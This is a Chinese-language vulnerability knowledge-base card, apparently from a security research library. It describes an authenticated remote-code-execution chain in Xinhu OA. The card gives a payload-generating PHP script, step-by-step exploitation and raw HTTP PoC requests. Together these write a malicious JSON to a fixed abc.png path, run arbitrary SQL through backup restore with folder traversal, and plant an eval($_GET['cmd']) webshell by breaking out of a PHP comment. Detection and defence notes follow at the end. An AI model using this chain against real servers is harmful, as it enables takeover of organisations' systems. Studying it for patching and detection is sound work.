---
id: web-generic-file-upload-xinhu-savetopdf-fixed-name-abc-png-chain
title: 信呼OA savetopdfAjax 把 imgbase64 固定写入 upload/logs/<年月>/abc.png，投放恶意备份 JSON 经 createsql 改 flow_set.name 与生成 PHP 完成 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: xinhu-savetopdf-fixed-filename-write-chain
tags:
- web
- php
- xinhu
- oa
- file-write
- fixed-filename
- backup-restore
- arbitrary-sql
- rce
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:26:40+08:00'
  notes: 已对照原文全文与全部 18 张图核对（含 03/04 SVG 与补读的 01/02/05-10/13/14/16）：固定名 abc.png 写入、folder 指向 logs、createsql 改 flow_set.name id=124、mode_zzf08rneAction.php 注释闭合、cmd=phpinfo() 均得图证。修正 4 处：上传路由应为 a=savetopdf（ajaxbool=true 自动拼 Ajax，图11），删除无据的 v2.6.x 版本表述（图02 登录页为 v2.3.2），去掉原文未出现的 flag 回显，补充 createmode 已生成同名文件需先删除的 file_exists 前提。createtxt 为 fopen+fwrite（图06）。无来源泄漏；登录页版本仅目标环境，未设 affected_versions
url: /docs/web/generic/file-upload/web-generic-file-upload-xinhu-savetopdf-fixed-name-abc-png-chain/
draft: false
kb_aliases:
- 信呼OA savetopdfAjax
- imgbase64 固定文件名写入
- abc.png 写入
- upload/logs 可预测路径
- 备份恢复 folder 穿越
- 信呼 OA getshell 链
- createtxt 写文件
---

## 一句话结论

信呼 OA 的 `webmain/flow/flowopt/flowoptAction.php::savetopdfAjax` 把 POST 的 `imgbase64` 解码后交给 `rock->createtxt()` 写到**固定路径** `UPLOAD/logs/<date('Y-m')>/abc.png`（文件名不含随机数、目录只按年月可预测）；即使后续 fpdf 插件缺失导致接口返回错误，写入也已发生。由此可投放任意内容的 JSON：再用 `beifenAction::huifdatanewAjax` 的 `folder=.*/./logs/2025-03` 相对路径穿越读取该文件、执行其中 `createsql` 的任意 SQL 改写 `flow_set.name`，最后触发 `flowAction::inputAction` 生成含 `eval($_GET['cmd'])` 的 `mode_<num>Action.php`，访问即命令执行（原文全链实测 phpinfo 回显）。

## 原理

- **固定文件名写入点**：
  ```php
  public function savetopdfAjax() {
      $imgbase64 = $this->post('imgbase64');
      $path = ''.UPDIR.'/logs/'.date('Y-m').'/abc.png';
      $bo = $this->rock->createtxt($path, base64_decode($imgbase64));
      if(!$bo) return returnerror(''.UPDIR.'目录无写入权限');
      $pa1 = ''.ROOT_PATH.'/include/fpdf/fpdf.php';
      if(!file_exists($pa1)) return returnerror('没有安装fpdf插件');
      ...
  }
  ```
  `createtxt` 以 `fopen('w')` + `fwrite` 写文件（图06），内容 = `base64_decode(imgbase64)` 完全可控；路径中唯一的变量是 `date('Y-m')`，文件名固定为 `abc.png`。**先写文件、后检查 fpdf**，所以插件缺失时接口虽返回 `{"code":201,"success":false,"msg":"没有安装fpdf插件..."}`，`upload/logs/YYYY-MM/abc.png` 已经落盘——写入成功的判定应直接访问该路径。
- **为什么能被后续利用**：备份恢复接口 `huifdatanewAjax` 从 `UPDIR/data/<folder>/<sid>` 读取文件并 `json_decode`，当 JSON 中的表名不在数据库现有表内时取该对象的 `createsql` 交给 `$this->db->query($createsql, false)` 直接执行；`folder`/`sid` 均来自 POST。`folder` 形如 `.*/./logs/2025-03` 的相对片段可以把读取路径指到上传目录的 `logs/2025-03/abc.png`，`sid=abc.png` 作为 JSON 顶层的键。
- **为什么绕过字符过滤**：后台新增流程模块时 `xssrepstr` 会删 `(`,`)`,`*`,`<`,`>`,空格,反引号等字符（不含 `/`），`*/eval($_GET['cmd']);/*` 的 `*`、`(`、`)` 过不了 UI 输入；改走 SQL 直接更新 `flow_set.name` 完全绕开该过滤。
- **生成 PHP 的最后一跳**：`flowAction::inputAction` 在 `webmain/flow/input/mode_<num>Action.php` 不存在时，把 `flow_set` 行的 `num` 与 `name` 拼进 PHP 模板并用 `createtxt` 落盘；`name` 位于块注释中，注入 `*/eval($_GET['cmd']);/*` 提前闭合注释，生成的文件顶层即 `eval`，访问 `index.php?cmd=phpinfo();&m=mode_<num>|input&d=flow&...` 直接执行。
- **为什么整条链成立**：三个环节的「数据来源」逐级提升——① 写入点内容可控且路径可预测；② 备份恢复把文件内容当 SQL 执行；③ 模板生成把数据库字段当代码执行。任何一环的输入校验（文件名随机化、createsql 白名单、字段转义）都会断开链，而信呼在该版本三处都不设防。

## 触发条件

- 目标为信呼 OA（源码 rainrocka/xinhu，本文复现环境登录页显示 v2.3.2，安装后默认 admin/123456），攻击者已取得后台会话；备份恢复环节要求 `adminid=1`（内置超管）且 `systype != demo`；
- `UPLOAD`（upload）目录可写，且 `upload/logs/` 可被 Web 访问（默认成立）；
- `folder` 参数允许 `.*/./` 之类相对片段穿越到 logs 目录（同一接口在既有卡中用于指向 `face` 目录，机制同源）；
- 备份 JSON 内容以 `{` 开头（否则 `getbfdata` 会先走 `mcypt_decrypt`）；
- `webmain/flow/input/` 可写且可被 PHP 解析，目标 `mode_<num>Action.php` 尚不存在。

## 利用步骤

1. 生成恶意备份 JSON 的 base64（第一层键为固定文件名 `abc.png`，第二层为要执行的 SQL）：
   ```php
   <?php
   $arr = array(
       "abc.png" => array("createsql" => "update flow_set set name=\"*/eval($_GET['cmd']);/*\" where id=160;")
   );
   echo base64_encode(json_encode($arr));
   ```
2. 上传：`POST /index.php?m=flowopt&d=flow&a=savetopdf&ajaxbool=true`（ajaxbool=true 时路由自动拼出 savetopdfAjax，图11），`imgbase64=<上一步 base64>`。接口可能返回 fpdf 缺失错误，但文件已写到 `upload/logs/2025-03/abc.png`，可直接 `GET` 该路径确认内容。
3. 创建流程模块拿到 `flow_set` 行与合法 `num`：`POST /index.php?m=flowview&d=main&a=createmode`，`name=123` → 响应 `{"data":{"name":"124.123 (zzf08rne)","id":124,"num":"zzf08rne"}}`。
4. 按第 3 步返回的模块 id 重新生成第 1 步 payload（`where id=` 换成该 id，本文为 124）并再次上传，然后触发备份恢复执行 SQL：`POST /index.php?a=huifdatanew&d=system&m=beifen&ajaxbool=true`，`sid=abc.png&folder=.*/./logs/2025-03`；响应「表已恢复」（可能带 `Undefined offset: -1` 的 Notice），数据库中 `flow_set.name` 已被改为 `*/eval($_GET['cmd']);/*`。
5. 触发生成 PHP：第 3 步 createmode 会在 inputAction 中先生成同名 `mode_zzf08rneAction.php`（此时 name=123），需先删除该文件（源码 `if(!file_exists($apath))` 才重新写入），再访问 `GET /index.php?a=input&m=flow&d=main&setid=124`（即 flowAction::inputAction），文件被写入 payload 内容，含 `eval($_GET['cmd']);`（图17）。
6. 访问生成的 webshell：`GET /index.php?cmd=phpinfo();&m=mode_zzf08rne|input&d=flow&a=ajaxbool=true`（或直接访问 `/webmain/flow/input/mode_zzf08rneAction.php?cmd=phpinfo();`），页面返回 phpinfo，证明代码执行。

## PoC

```http
POST /index.php?m=flowopt&d=flow&a=savetopdf&ajaxbool=true HTTP/1.1
Host: target
Cookie: <后台 admin 会话>

imgbase64=<base64(json: {"abc.png":{"createsql":"update flow_set set name=\"*/eval($_GET['cmd']);/*\" where id=160;"}})>
```

```http
# 确认写入（路径固定，仅年月变化）
GET /upload/logs/2025-03/abc.png HTTP/1.1

# 借 folder 相对路径读取并执行 createsql
POST /index.php?a=huifdatanew&d=system&m=beifen&ajaxbool=true HTTP/1.1
Content-Type: application/x-www-form-urlencoded

sid=abc.png&folder=.*/./logs/2025-03
```

```text
# 生成的 mode_zzf08rneAction.php 片段（原文图17）
此文件是流程模块【zzf08rne.*/eval($_GET['cmd']);/*】对应控制器接口文件。

# 访问获取 phpinfo（原文图18，PHP 7.3.4 / nginx）
GET /index.php?cmd=phpinfo();&m=mode_zzf08rne|input&d=flow&a=ajaxbool=true
```

## 变体与关联

- 前置写入的替代：同产品 `openkqj` headpic 写 `kqj<snid>_u<uid>.jpg`（`web-generic-file-upload-xinhu-openkqj-headpic-controlled-filename-write`）；本卡是固定名 `abc.png` + 仅年月可预测的 `logs` 目录，二者都能为备份恢复提供 JSON。
- 后续两跳的既有卡：`web-generic-sqli-xinhu-beifen-huifdatanew-createsql-arbitrary-sql`（createsql 任意 SQL，含 `folder=.*/./face` 用法）与 `web-php-rce-xinhu-flowaction-inputaction-generated-mode-file-comment-breakout`（flow_set.name 注释闭合生成 `mode_*Action.php`）。本卡新增的是 writesavetopdf 写入点与「folder 指向 logs」的连接方式。
- 变体：写入内容可换成任意格式（图片马、模板、其它解析器输入）；`abc.png` 若所在目录被当作静态或解析目录，还可用于其他二次利用。
- 边界：savetopdfAjax 需后台会话；fpdf 缺失不影响写入但返回错误易被误判失败；`folder` 相对片段的解析依赖部署路径层级。

## 检测与防御

- 检测：`savetopdfAjax` 请求的 `imgbase64` 解码后不是图片（JSON/PHP/脚本）；`upload/logs/<年月>/abc.png` 被创建或访问；`huifdatanew` 请求中 `folder` 含 `.*/./`、`..` 或 `sid` 指向 upload/logs；`flow_set.name` 出现 `*/`、`eval`、`$_GET`；`mode_*Action.php` 新增且含 `eval`。
- 防御：上传/导出类接口的文件名必须随机化并校验内容类型，禁止固定文件名；备份恢复禁止执行 `createsql` 原始 SQL，表名/字段白名单 + 参数化；`folder`/`sid` 用 `realpath` 前缀校验，切断 `.*/./` 与 `../` 穿越；生成 PHP 时不要拼接数据库字段（改固定控制器）；Web 目录不可写、日志/上传目录禁止脚本解析与跨目录读取。
